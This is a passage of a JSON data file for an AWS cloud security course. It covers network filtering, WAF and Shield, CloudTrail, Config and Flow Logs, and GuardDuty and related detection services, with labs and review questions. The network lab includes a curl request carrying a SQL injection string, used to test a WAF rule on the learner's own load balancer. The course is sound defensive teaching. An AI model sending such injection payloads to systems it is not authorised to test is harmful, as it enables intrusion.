        "Open IAM Access Analyzer and confirm the bucket has no public or external access finding.",
        "Clean up: delete all object versions, the bucket, and disable Macie if you do not want it after the trial."
      ],
      "verify": "The HTTP request is denied by the bucket policy, a deleted object is restored from its earlier version, and Macie shows a finding for the dummy card numbers."
    },
    "resources": [
      {
        "t": "Security best practices for Amazon S3",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/security-best-practices.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Blocking public access to your Amazon S3 storage",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Controlling ownership of objects and disabling ACLs",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/about-object-ownership.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Protecting data with server-side encryption",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/UsingServerSideEncryption.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Locking objects with Object Lock",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/object-lock.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon Macie?",
        "u": "https://docs.aws.amazon.com/macie/latest/user/what-is-macie.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "flAWS challenge",
        "u": "http://flaws.cloud/",
        "k": "Lab",
        "free": true
      }
    ],
    "check": [
      {
        "q": "A bucket policy grants Principal \"*\" s3:GetObject, but nobody outside can read the objects. Why might that be?",
        "a": "Block Public Access is probably on at the bucket or account level, which overrides policies that grant public access. Other possibilities are an explicit deny elsewhere, objects encrypted with SSE-KMS where outsiders have no decrypt rights, or an SCP or RCP limiting access. BPA is the most common reason and is the intended safety net."
      },
      {
        "q": "What is the difference between SSE-S3 and SSE-KMS from a security point of view?",
        "a": "Both encrypt at rest with AES-256. With SSE-KMS, reading also requires kms:Decrypt on the key, so the key policy becomes a second access control, and each use is logged in CloudTrail. SSE-S3 adds no separate access control: anyone allowed to read the object gets it decrypted."
      },
      {
        "q": "How would you protect S3 backups against an attacker who gets admin in the production account?",
        "a": "Replicate backups to a separate, locked-down backup account the production admins cannot access, with S3 Object Lock in compliance mode for the retention period and versioning on. Use an SCP to stop disabling replication or Object Lock. That way even full control of production cannot delete the backups."
      },
      {
        "q": "Macie reports credit card numbers in a bucket used by the analytics team. What do you do?",
        "a": "Confirm the finding by checking the sample, then find out who owns the data and whether it is allowed to be there. Check who has access and whether it was exposed, using Access Analyzer and CloudTrail data events if enabled. Then restrict access, and work with the owner to remove, mask or tokenise the data, because storing raw card numbers brings the bucket into PCI DSS scope."
      },
      {
        "q": "Why are long-lived presigned URLs a risk?",
        "a": "Anyone who has the URL can use it until it expires, with the signer's permissions for that object, and there is no login involved. If it is pasted into a ticket, chat or email it can spread widely. Keep expiry short, and know that a URL signed with temporary role credentials stops working when those credentials expire."
      }
    ]
  },
  "s-netsec": {
    "bg": "In a data centre you protected the network with physical firewalls, VLANs and access lists, the same things you saw as a network operations engineer. In AWS the network is software-defined, so the controls become API settings: security groups, network ACLs, firewalls and web application firewalls. Attacks moved up the stack too: distributed denial of service (DDoS) attacks flood services with traffic, and web attacks such as SQL injection arrive inside normal HTTPS requests that a port-based firewall allows. AWS WAF (2015) and AWS Shield (2016) were built for these layers. A cloud security engineer must design defence in depth across all of them and explain why a packet was or was not allowed.",
    "explain": [
      "The VPC topic covered subnets, route tables, internet and NAT gateways. Here we cover the filtering controls, from layer 3 to layer 7, and how to choose between them.",
      {
        "h": "Security groups: stateful, per interface"
      },
      "A **security group (SG)** is a virtual firewall attached to an elastic network interface (ENI), so to an EC2 instance, RDS database, Lambda in a VPC, load balancer or endpoint. Key facts:",
      {
        "ul": [
          "**Allow rules only.** There is no deny rule; anything not allowed is dropped.",
          "**Stateful.** If inbound traffic is allowed, the reply is automatically allowed out, and vice versa. You do not write rules for return traffic.",
          "**Sources can be other security groups**, not just IP ranges. `Allow 5432 from sg-app` means \"from anything wearing the app security group\", which keeps working as instances scale.",
          "All rules are evaluated together; order does not matter."
        ]
      },
      "A classic three-tier design: the ALB security group allows 443 from `0.0.0.0/0`; the app SG allows 8080 only from the ALB SG; the database SG allows 5432 only from the app SG. No tier except the load balancer is reachable from the internet, and admins use Systems Manager Session Manager instead of opening port 22.",
      {
        "h": "Network ACLs: stateless, per subnet"
      },
      "A **network ACL (NACL)** filters traffic entering and leaving a subnet. It is **stateless**, so you must allow the reply traffic explicitly, usually the **ephemeral port** range 1024-65535 that clients use for return connections. Rules are numbered and processed in order, lowest first, and the first match wins; NACLs support **deny** rules. Use them as a coarse second layer, for example to block a known bad IP range for a whole subnet quickly during an incident. The default NACL allows everything.",
      {
        "h": "Firewalls and private connectivity"
      },
      {
        "ul": [
          "**AWS Network Firewall**: a managed, stateful firewall inserted into your VPC routing, with Suricata-compatible rules for intrusion prevention (IPS) and domain-based egress filtering, for example allowing outbound HTTPS only to `*.amazonaws.com` and your payment provider.",
          "**Route 53 Resolver DNS Firewall**: blocks DNS lookups of known malicious or unapproved domains, which stops a lot of malware callbacks and data exfiltration over DNS.",
          "**VPC endpoints**: gateway endpoints (S3, DynamoDB) and interface endpoints (AWS PrivateLink) let private subnets reach AWS services without going over the internet. Endpoint policies can then restrict which buckets or actions are reachable, which is a strong data-exfiltration control.",
          "**AWS Firewall Manager**: applies WAF rules, security group policies, Shield Advanced and Network Firewall policies across all accounts in an organization."
        ]
      },
      {
        "h": "AWS WAF: layer 7 filtering"
      },
      "**AWS WAF** inspects HTTP(S) requests in front of CloudFront, Application Load Balancers, API Gateway, AppSync, Cognito user pools and some other services. A **web ACL** holds **rules**; each rule matches on IP, country, headers, URI, query string, body, and so on, and takes an action: allow, block, count, CAPTCHA or challenge. **Managed rule groups** from AWS (the Core rule set, Known bad inputs, SQL database, IP reputation, Bot Control, Account Takeover Prevention) and from vendors save you from writing signatures. **Rate-based rules** block an IP that sends too many requests in a time window, which slows brute-force login attempts and simple floods.",
      {
        "code": "aws wafv2 list-available-managed-rule-groups --scope REGIONAL --region ap-south-1\n# Start new rules in COUNT mode, review the WAF logs, then switch to BLOCK",
        "lang": "bash"
      },
      "The most important practice: deploy new rules in **count mode** first and read the logs, because a blocking rule that matches legitimate traffic is an outage you caused. WAF reduces risk but does not fix vulnerable code; SQL injection must still be fixed in the application (you will do this in the Application security phase).",
      {
        "h": "Shield: DDoS protection"
      },
      "**AWS Shield Standard** is automatic and free for all customers and protects against common network and transport layer (layer 3 and 4) attacks such as SYN floods and UDP reflection. **Shield Advanced** is a paid subscription (check the current pricing page) that adds detection for your specific resources, application layer protection together with WAF, access to the AWS Shield Response Team, and cost protection for scaling charges caused by an attack. Architecture is part of DDoS defence too: put CloudFront and Route 53 in front, because they absorb traffic at the edge, and use Auto Scaling.",
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "SSH (22) or RDP (3389) open to `0.0.0.0/0`. Bots find these within minutes.",
          "Databases in public subnets or with public IPs.",
          "Unrestricted egress (the default SG allows all outbound): compromised hosts can call out to anywhere. Restrict egress where you can.",
          "Forgetting NACL return traffic and then \"fixing\" it by allowing all.",
          "WAF in front of CloudFront, but the origin ALB is still reachable directly from the internet, so attackers bypass WAF. Restrict the origin to CloudFront using the managed prefix list or a secret header.",
          "Assuming a security group stops attacks inside allowed traffic. It does not see payloads."
        ]
      },
      "Traditional skills from network operations carry over directly: thinking in flows, ports and return paths. Current tooling adds VPC Reachability Analyzer and Network Access Analyzer, which answer \"can A reach B, and why?\" without sending a packet, and AI assistants can explain a WAF log line, but the source of truth is always the rule configuration."
    ],
    "terms": [
      [
        "Security group",
        "A stateful virtual firewall attached to a network interface that only has allow rules."
      ],
      [
        "Network ACL (NACL)",
        "A stateless, ordered list of allow and deny rules applied to traffic entering or leaving a subnet."
      ],
      [
        "Stateful",
        "A firewall that remembers connections and automatically allows the reply traffic."
      ],
      [
        "Stateless",
        "A firewall that judges each packet alone, so reply traffic needs its own rule."
      ],
      [
        "Ephemeral ports",
        "Short-lived high-numbered ports (typically 1024-65535) a client uses as the source port for a connection; replies go back to them."
      ],
      [
        "ENI",
        "Elastic network interface: a virtual network card in a VPC, with private IPs and security groups."
      ],
      [
        "AWS Network Firewall",
        "A managed stateful network firewall and intrusion prevention service placed in VPC traffic paths."
      ],
      [
        "IPS",
        "Intrusion prevention system: inspects traffic for attack patterns and blocks matches."
      ],
      [
        "VPC endpoint",
        "A private connection from a VPC to an AWS service, so traffic does not go over the internet. Can carry an endpoint policy."
      ],
      [
        "AWS WAF",
        "A web application firewall that filters HTTP(S) requests using rules on IPs, headers, paths and bodies."
      ],
      [
        "Web ACL",
        "The container of WAF rules and a default action, attached to a resource such as CloudFront or an ALB."
      ],
      [
        "Rate-based rule",
        "A WAF rule that blocks a source sending more than a set number of requests in a time window."
      ],
      [
        "DDoS",
        "Distributed denial of service: overwhelming a service with traffic from many sources so real users cannot reach it."
      ],
      [
        "AWS Shield",
        "AWS DDoS protection. Standard is automatic and free; Advanced is a paid subscription with extra protection and support."
      ],
      [
        "Defence in depth",
        "Using several independent layers of controls so that one failure does not lead to compromise."
      ]
    ],
    "lab": {
      "title": "Three-tier security groups and a WAF rule in count mode",
      "cost": "A few dollars; delete after",
      "steps": [
        "Set a budget alarm. An Application Load Balancer and a web ACL are charged per hour and per rule; check the ELB and WAF pricing pages and delete everything the same day.",
        "In the default VPC, create security groups sg-alb (inbound 80 from 0.0.0.0/0) and sg-web (inbound 80 only from sg-alb). Use `aws ec2 create-security-group` and `authorize-security-group-ingress --source-group`.",
        "Launch a free-tier t3.micro or t2.micro Amazon Linux instance with sg-web and user data that installs and starts a web server (`dnf install -y httpd && systemctl start httpd`). Give it no SSH rule; use Session Manager if you need a shell.",
        "Create an ALB with sg-alb and a target group containing the instance. Browse to the ALB DNS name and confirm the page loads, then try the instance public IP directly: it should time out.",
        "In WAF and Shield, create a Regional web ACL in the same Region, add the AWS managed Core rule set and SQL database rule group in Count mode, and attach it to the ALB.",
        "Send test requests: `curl \"http://<alb-dns>/?id=1%27%20OR%20%271%27=%271\"`. In the web ACL, open Sampled requests and see which rule counted it.",
        "Switch the SQL rule group to Block (override to none) and repeat: you now get HTTP 403.",
        "Run VPC Reachability Analyzer from the internet gateway to the instance ENI on port 80 and read why it is not reachable.",
        "Clean up: delete the web ACL, ALB, target group, instance and security groups."
      ],
      "verify": "The ALB serves the page, the instance IP is unreachable directly, and the SQL injection test request appears as counted, then blocked with a 403."
    },
    "resources": [
      {
        "t": "Control traffic to your AWS resources using security groups",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/vpc-security-groups.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Control subnet traffic with network access control lists",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/vpc-network-acls.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS WAF developer guide",
        "u": "https://docs.aws.amazon.com/waf/latest/developerguide/waf-chapter.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Managed Rules rule groups list",
        "u": "https://docs.aws.amazon.com/waf/latest/developerguide/aws-managed-rule-groups-list.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "How AWS Shield works",
        "u": "https://docs.aws.amazon.com/waf/latest/developerguide/shield-chapter.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is AWS Network Firewall?",
        "u": "https://docs.aws.amazon.com/network-firewall/latest/developerguide/what-is-aws-network-firewall.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Access AWS services through AWS PrivateLink (VPC endpoints)",
        "u": "https://docs.aws.amazon.com/vpc/latest/privatelink/vpc-endpoints.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Compare security groups and network ACLs.",
        "a": "Security groups attach to network interfaces, are stateful and have only allow rules evaluated together. NACLs attach to subnets, are stateless so return traffic needs rules, support deny, and are evaluated in number order with first match winning. In practice security groups do most of the work and NACLs are a coarse extra layer, for example to block a bad IP range quickly."
      },
      {
        "q": "A web server in a subnet with a custom NACL can receive requests but clients never get a response. What is the likely cause?",
        "a": "The NACL is stateless, so the outbound rules must allow the reply traffic to the client's ephemeral ports, typically 1024-65535. If only port 80 or 443 is allowed outbound, replies are dropped. Add an outbound rule for the ephemeral range to the client destinations."
      },
      {
        "q": "You put WAF on CloudFront, but attackers still reach the app with SQL injection payloads. What happened?",
        "a": "The origin load balancer is probably directly reachable from the internet, so attackers bypass CloudFront and WAF. Restrict the ALB security group to the CloudFront origin-facing managed prefix list and, optionally, require a secret custom header that only CloudFront adds. Also attach WAF to the ALB itself if needed, and fix the SQL injection in code."
      },
      {
        "q": "Your team asks whether they need Shield Advanced. How do you answer?",
        "a": "Shield Standard already protects every account against common layer 3 and 4 attacks for free. Shield Advanced is worth considering for internet-facing, business-critical applications where downtime is costly: it adds tailored detection, layer 7 protection with WAF, the Shield Response Team and cost protection. Check the current pricing and compare it with the business impact of an outage."
      },
      {
        "q": "How would you stop a compromised EC2 instance in a private subnet from sending data to the internet?",
        "a": "Remove or restrict the route to the NAT gateway, tighten the security group's outbound rules, and use AWS Network Firewall or DNS Firewall to allow only approved destinations. Use VPC endpoints with endpoint policies so AWS service traffic, such as S3, can only reach your own buckets. For the incident itself, isolate the instance with a quarantine security group that has no rules."
      }
    ]
  },
  "s-logging": {
    "bg": "You cannot investigate what you did not record. In AWS almost everything, from launching a server to changing a firewall, is an API call, so the API log is the closest thing to a security camera for the whole account. AWS CloudTrail (2013) records those API calls, AWS Config (2014) records how each resource's configuration changed over time, and VPC Flow Logs (2015) record network traffic metadata, much like NetFlow on the routers you know. Incident response, threat detection, compliance audits and the auto-remediation project in this phase all depend on these three log sources. A cloud security engineer must know what each records, what it misses, how to protect it and how to query it.",
    "explain": [
      {
        "h": "CloudTrail: who did what, when, from where"
      },
      "Every AWS API call, from the console, CLI, SDK or another AWS service, produces a CloudTrail **event**. A **management event** is a control-plane action such as `CreateUser`, `RunInstances`, `PutBucketPolicy` or `ConsoleLogin`. A **data event** is a high-volume data-plane action such as S3 `GetObject` or Lambda `Invoke`; these are off by default and cost extra. **Network activity events** record calls passing through VPC endpoints. **Insights events** flag unusual spikes in API call rates or error rates.",
      "**Event history** in the console keeps the last 90 days of management events for free, per Region, but you cannot customise it. For real security you create a **trail** that delivers events to an S3 bucket, ideally an **organization trail** covering all accounts and all Regions, with the bucket in a separate log archive account. A shortened event looks like this:",
      {
        "code": "{\n  \"eventTime\": \"2026-03-04T10:15:22Z\",\n  \"eventSource\": \"iam.amazonaws.com\",\n  \"eventName\": \"CreateAccessKey\",\n  \"awsRegion\": \"us-east-1\",\n  \"sourceIPAddress\": \"203.0.113.50\",\n  \"userAgent\": \"aws-cli/2.15.0\",\n  \"userIdentity\": {\n    \"type\": \"AssumedRole\",\n    \"arn\": \"arn:aws:sts::111122223333:assumed-role/dev-role/priya\",\n    \"accessKeyId\": \"ASIAEXAMPLE\"\n  },\n  \"requestParameters\": {\"userName\": \"backup-svc\"},\n  \"responseElements\": {\"accessKey\": {\"accessKeyId\": \"AKIAEXAMPLE\", \"status\": \"Active\"}},\n  \"errorCode\": null\n}",
        "lang": "json"
      },
      "Read it like an incident analyst: the dev role, used by session name priya, created a long-lived access key for another user from an external IP. That is a classic persistence step, and exactly what you would alert on. Note that IAM is a global service, so its events are recorded in us-east-1.",
      "Protect the trail: enable **log file integrity validation** (CloudTrail writes signed digest files so you can prove logs were not changed), encrypt with SSE-KMS, lock the bucket with Object Lock or a strict bucket policy, and use an SCP to deny `cloudtrail:StopLogging`, `DeleteTrail` and `UpdateTrail` in member accounts. Attackers commonly try to stop logging first.",
      "**CloudTrail Lake** is a managed store you can query with SQL; **Amazon Athena** can query trail files in S3 with SQL as well (cheaper for occasional use); **CloudWatch Logs** integration lets you create metric filters and alarms, for example on root logins.",
      {
        "h": "AWS Config: what the configuration was, and is it compliant"
      },
      "AWS Config records a **configuration item** each time a supported resource changes: a security group rule added, a bucket policy changed, encryption turned off. You can see the full timeline of a resource and the CloudTrail event that caused each change. **Config rules** evaluate resources against desired settings, using AWS managed rules (such as `restricted-ssh`, `s3-bucket-public-read-prohibited`, `cloudtrail-enabled`) or custom rules written in Lambda or Guard. **Conformance packs** group rules, for example for CIS or PCI DSS. **Remediation actions** can run Systems Manager Automation documents to fix non-compliant resources, which is the basis of this phase's project. Config charges per configuration item recorded and per rule evaluation, so check the pricing page and limit recording in a lab.",
      {
        "h": "VPC Flow Logs: who talked to whom"
      },
      "Flow logs capture metadata (not packet contents) about IP traffic for a VPC, subnet or network interface, and publish it to CloudWatch Logs, S3 or Data Firehose. The default record format is:",
      {
        "code": "version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status\n2 111122223333 eni-0a1b2c3d 198.51.100.7 10.0.1.25 51544 22 6 4 240 1709547000 1709547060 REJECT OK",
        "lang": "text"
      },
      "This line shows an internet host trying SSH (port 22, protocol 6 = TCP) on an instance and being **REJECT**ed by a security group or NACL. Custom formats can add fields such as `vpc-id`, `pkt-srcaddr` and `flow-direction`. Flow logs help you spot port scans, unexpected outbound connections (possible exfiltration or crypto-mining pools) and prove what an instance connected to during an incident. They do not log traffic to the Amazon DNS resolver or the instance metadata service; use Route 53 Resolver query logs for DNS.",
      {
        "h": "Other logs worth knowing"
      },
      {
        "ul": [
          "S3 server access logs, ELB access logs, CloudFront logs and WAF logs for web-layer evidence.",
          "Route 53 Resolver query logs for DNS lookups from your VPCs.",
          "Amazon EKS audit logs and Lambda logs in CloudWatch (later phases).",
          "Amazon Security Lake collects AWS and third-party security logs into a data lake in your account using the OCSF (Open Cybersecurity Schema Framework) format, so a SIEM (covered in the Detection phase) can read them consistently."
        ]
      },
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "Relying on 90-day Event history instead of a trail, then needing logs from four months ago.",
          "Trails in only one Region: attackers like to launch resources in Regions you never use.",
          "Logs stored in the same account an attacker controls, without Object Lock or a separate log archive account.",
          "No data events on sensitive buckets, so you cannot say which objects were read in a breach.",
          "Collecting logs but never alerting on them. Logs only help if a detection, a query or a person looks at them."
        ]
      },
      "Regulators care too: India's CERT-In directions of April 2022 require service providers and other covered entities to keep ICT system logs for a rolling 180 days within India and report certain incidents within 6 hours, so log retention is a compliance requirement, not just good practice."
    ],
    "terms": [
      [
        "AWS CloudTrail",
        "The AWS service that records API calls made in an account: who made them, when, from where and with what result."
      ],
      [
        "Management event",
        "A CloudTrail record of a control-plane operation that creates, changes or deletes resources or settings."
      ],
      [
        "Data event",
        "A CloudTrail record of a high-volume data operation such as reading an S3 object. Off by default and charged separately."
      ],
      [
        "Trail",
        "A CloudTrail configuration that delivers events continuously to an S3 bucket and optionally CloudWatch Logs."
      ],
      [
        "Organization trail",
        "A trail created in the management or delegated administrator account that logs every account in an AWS Organization."
      ],
      [
        "Log file integrity validation",
        "A CloudTrail feature that writes signed hash digests so you can prove log files were not modified or deleted."
      ],
      [
        "CloudTrail Lake",
        "A managed CloudTrail event store that you query with SQL."
      ],
      [
        "Amazon Athena",
        "A serverless service for running SQL queries directly on files stored in S3."
      ],
      [
        "AWS Config",
        "A service that records resource configurations over time and checks them against rules."
      ],
      [
        "Configuration item",
        "A point-in-time record of a resource's configuration, relationships and metadata in AWS Config."
      ],
      [
        "Config rule",
        "A check, managed or custom, that marks resources compliant or non-compliant with a desired setting."
      ],
      [
        "Conformance pack",
        "A bundle of Config rules and remediation actions deployed together, often mapped to a standard."
      ],
      [
        "VPC Flow Logs",
        "Records of IP traffic metadata (addresses, ports, protocol, bytes, accept or reject) for VPC network interfaces."
      ],
      [
        "OCSF",
        "Open Cybersecurity Schema Framework: an open, vendor-neutral format for security log and finding data."
      ],
      [
        "CERT-In",
        "Indian Computer Emergency Response Team, the national agency that issues cyber security directions and receives incident reports in India."
      ]
    ],
    "lab": {
      "title": "Build an org-style trail and hunt in it with Athena",
      "cost": "Free tier",
      "steps": [
        "Create an S3 bucket `<yourname>-trail-logs` in ap-south-1. In CloudTrail, Create trail, name it `lab-trail`, choose that bucket, enable log file validation, and keep it multi-Region (the default). One copy of management events per Region is free; data events cost extra, so leave them off.",
        "Generate activity: create and delete an IAM user, create a security group with port 22 open to 0.0.0.0/0, then delete it.",
        "Wait about 15 minutes, then in CloudTrail Event history filter Event name = AuthorizeSecurityGroupIngress and open the event. Note userIdentity, sourceIPAddress and requestParameters.",
        "In CloudTrail Event history, choose Create Athena table, pick the trail's bucket as the storage location and create the table.",
        "In Athena, set a query result location in S3 and run: `SELECT eventtime, eventname, useridentity.arn, sourceipaddress FROM <table> WHERE eventname IN ('CreateUser','DeleteUser','AuthorizeSecurityGroupIngress') ORDER BY eventtime DESC LIMIT 20;`",
        "Validate log integrity: `aws cloudtrail validate-logs --trail-arn <trail-arn> --start-time <ISO time an hour ago>`.",
        "Enable a VPC flow log on the default VPC to CloudWatch Logs (create a log group and let the console create the IAM role), wait 10 minutes, and look for REJECT records in Logs Insights with `filter action=\"REJECT\" | stats count() by srcAddr | sort count() desc | limit 10`.",
        "Clean up: delete the flow log and log group, and stop or delete the trail and its bucket when you finish this phase."
      ],
      "verify": "The Athena query returns your CreateUser and AuthorizeSecurityGroupIngress events, validate-logs reports the digest files as valid, and Logs Insights shows rejected connection attempts."
    },
    "resources": [
      {
        "t": "What is AWS CloudTrail?",
        "u": "https://docs.aws.amazon.com/awscloudtrail/latest/userguide/cloudtrail-user-guide.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Validating CloudTrail log file integrity",
        "u": "https://docs.aws.amazon.com/awscloudtrail/latest/userguide/cloudtrail-log-file-validation-intro.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Query AWS CloudTrail logs (Amazon Athena)",
        "u": "https://docs.aws.amazon.com/athena/latest/ug/cloudtrail-logs.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What Is AWS Config?",
        "u": "https://docs.aws.amazon.com/config/latest/developerguide/WhatIsConfig.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Logging IP traffic using VPC Flow Logs",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/flow-logs.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon Security Lake?",
        "u": "https://docs.aws.amazon.com/security-lake/latest/userguide/what-is-security-lake.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "CERT-In (Indian Computer Emergency Response Team)",
        "u": "https://www.cert-in.org.in/",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What is the difference between CloudTrail, Config and VPC Flow Logs?",
        "a": "CloudTrail records API calls: who did what, when and from where. Config records the resulting configuration of each resource over time and checks it against rules. Flow Logs record network traffic metadata between IP addresses and ports. In an investigation you use all three: CloudTrail for the action, Config for what changed, Flow Logs for what talked to what."
      },
      {
        "q": "An attacker with admin rights in a member account runs StopLogging on your trail. How should your design have handled this?",
        "a": "Use an organization trail managed from the management or log archive account, which member accounts cannot stop or modify. Add an SCP that denies cloudtrail:StopLogging, DeleteTrail and UpdateTrail, deliver logs to a separate log archive account with Object Lock, and alert on any StopLogging attempt. Even if the call fails, the attempt itself is a strong sign of compromise."
      },
      {
        "q": "After a data leak, management asks which files were downloaded from a bucket last month. What do you need?",
        "a": "CloudTrail data events for S3 (GetObject) or S3 server access logs on that bucket, enabled before the incident. Management events alone only show bucket-level changes, not object reads. If neither was enabled you can only infer from other evidence, which is why data events should be on for sensitive buckets."
      },
      {
        "q": "A flow log line shows ACCEPT for traffic from 10.0.1.25 to an unknown public IP on port 3333 every few seconds. What might it be and what do you do?",
        "a": "Regular outbound connections to an unusual port can indicate a crypto-mining pool or a command-and-control channel. Check the IP's reputation, look at GuardDuty findings for that instance, and review CloudTrail for how the instance was launched or changed. If suspicious, isolate the instance and preserve evidence before terminating it."
      },
      {
        "q": "Why does log file integrity validation matter?",
        "a": "It lets you prove in an investigation or audit that log files were not altered or deleted after delivery, because CloudTrail signs hourly digest files containing hashes of each log file. Without it, an attacker with bucket access could edit logs and you could not show the evidence is trustworthy. Run validate-logs as part of incident evidence handling."
      }
    ]
  },
  "s-detect": {
    "bg": "Logs are raw material; nobody can read millions of CloudTrail events by hand. Threat detection services turn logs into findings that say \"this looks like an attack, here is the evidence\". Amazon GuardDuty launched in 2017 to analyse CloudTrail, VPC Flow Logs and DNS logs for known attacker behaviour, Amazon Inspector scans workloads for vulnerabilities, Amazon Detective (2020) helps investigate, and AWS Security Hub gathers everything in one place. In a security operations role, these findings are the alerts you will triage every day, much like the incident queue you know from network operations, so you must understand where each finding comes from and what to do with it.",
    "explain": [
      "Four services, four jobs. Do not mix them up in an interview:",
      {
        "ul": [
          "**GuardDuty**: detects active threats (someone is doing something bad now).",
          "**Inspector**: finds vulnerabilities (something could be exploited).",
          "**Security Hub**: collects, normalises, prioritises and tracks findings, and checks configuration against standards.",
          "**Detective**: helps you investigate a finding by showing related activity over time."
        ]
      },
      {
        "h": "Amazon GuardDuty"
      },
      "GuardDuty reads **foundational data sources** directly from AWS, without you enabling or paying for those logs separately: CloudTrail management events, VPC Flow Logs and Route 53 DNS query logs. Optional **protection plans** add S3 data events, EKS audit logs, runtime monitoring (an agent on EC2, ECS and EKS), malware protection for EBS volumes and S3 uploads, RDS login activity and Lambda network activity. It combines threat intelligence (known bad IPs and domains), anomaly detection with machine learning, and rules.",
      "Finding types follow the pattern `ThreatPurpose:ResourceType/ThreatFamily.Detail`. Examples you should recognise:",
      {
        "ul": [
          "`UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS`: credentials from an EC2 instance role are being used from outside AWS, a strong sign they were stolen, often through SSRF to the instance metadata service.",
          "`CryptoCurrency:EC2/BitcoinTool.B!DNS`: an instance is querying domains linked to cryptocurrency mining.",
          "`Recon:IAMUser/MaliciousIPCaller`: API calls from a known malicious IP.",
          "`Policy:IAMUser/RootCredentialUsage`: the root user was used.",
          "`Stealth:IAMUser/CloudTrailLoggingDisabled`: someone turned off CloudTrail."
        ]
      },
      "**Extended Threat Detection** correlates multiple signals over time into **attack sequence** findings, for example a credential used for discovery, then privilege escalation, then data access, mapped to MITRE ATT&CK tactics (covered in the Detection phase). Each finding has a severity (low, medium, high, critical). Use a **delegated administrator** account in Organizations so GuardDuty is on in every account and Region automatically. You can generate sample findings for testing, and **suppression rules** archive known-benign findings, such as a vulnerability scanner you own.",
      {
        "h": "Amazon Inspector"
      },
      "Inspector continuously scans EC2 instances (through the SSM agent, or agentless EBS snapshot scanning), container images in Amazon ECR and Lambda functions for known software vulnerabilities (CVEs, Common Vulnerabilities and Exposures) and, for EC2, unintended network reachability. Findings include an **Inspector score** that adjusts the base **CVSS** score using your environment, for example lowering it if the vulnerable port is not reachable. It can export a software bill of materials (SBOM, covered later in Supply chain) and has added code scanning features. Patch with Systems Manager Patch Manager and rebuild images.",
      {
        "h": "AWS Security Hub and Security Hub CSPM"
      },
      "Know the naming, because you will meet both. The service long known as Security Hub runs **security standards** (AWS Foundational Security Best Practices, CIS AWS Foundations Benchmark, PCI DSS, NIST SP 800-53) as automated **controls** built on AWS Config, and aggregates findings from GuardDuty, Inspector, Macie, IAM Access Analyzer, Firewall Manager and partner tools in the **ASFF** (AWS Security Finding Format). In 2025 AWS renamed this part **AWS Security Hub CSPM** (cloud security posture management) and launched a new **AWS Security Hub** on top of it, which correlates signals into **exposure findings**, shows attack paths, and uses OCSF format. In both, **automation rules** can change severity or suppress findings, and findings flow to EventBridge so you can create tickets, page someone or run a Lambda remediation. Pick a **home Region** and aggregate all Regions and accounts into it.",
      {
        "h": "Amazon Detective"
      },
      "Detective builds a **behaviour graph** from CloudTrail, Flow Logs, GuardDuty findings and EKS audit logs. From a GuardDuty finding you can pivot to the role or IP involved and see: which APIs it called, from which IPs and countries, compared with its normal baseline, over up to a year of data. Its **finding groups** cluster related findings into one story. Detective is an investigation tool, not an alerting one.",
      {
        "h": "Triage: what to do with a finding"
      },
      {
        "code": "aws guardduty list-detectors\naws guardduty create-sample-findings --detector-id <id> --finding-types \"Recon:EC2/PortProbeUnprotectedPort\"\naws guardduty list-findings --detector-id <id> --finding-criteria '{\"Criterion\":{\"severity\":{\"Gte\":7}}}'",
        "lang": "bash"
      },
      "A good triage habit for every finding: (1) What resource and identity are involved? (2) Is the activity expected (check with the owner, change tickets, known scanners)? (3) What else did that identity or IP do (CloudTrail, Detective)? (4) What is the blast radius? (5) Contain or close with a written reason. Document it in the ticket the way you did with ServiceNow incidents.",
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "Enabling services in one Region only. Attackers use Regions you ignore.",
          "Enabling everything but routing findings nowhere. Connect them to EventBridge, a ticketing system or a SIEM.",
          "Suppressing noisy findings broadly instead of with narrow conditions.",
          "Treating Inspector's CVSS score as the priority without considering reachability and data sensitivity.",
          "Forgetting cost: GuardDuty and Inspector bill on volume after a 30-day trial; check the pricing pages and use the usage estimates in each console."
        ]
      },
      "In the AI era, AWS and others add generative AI summaries of findings, and in this course's AI phase you will build a triage assistant. These save time, but the analyst still verifies against raw logs before acting."
    ],
    "terms": [
      [
        "Amazon GuardDuty",
        "An AWS threat detection service that analyses logs and runtime data to find malicious or unauthorised activity."
      ],
      [
        "Finding",
        "A record produced by a security service describing a possible issue, the affected resource, evidence and severity."
      ],
      [
        "Protection plan",
        "An optional GuardDuty feature that adds a data source, such as S3 data events or EKS audit logs."
      ],
      [
        "Attack sequence",
        "A GuardDuty Extended Threat Detection finding that links several related suspicious actions into one multi-stage attack."
      ],
      [
        "Suppression rule",
        "A filter that automatically archives findings matching set criteria, used for known-benign activity."
      ],
      [
        "Delegated administrator",
        "A member account in AWS Organizations given permission to manage a security service for all accounts."
      ],
      [
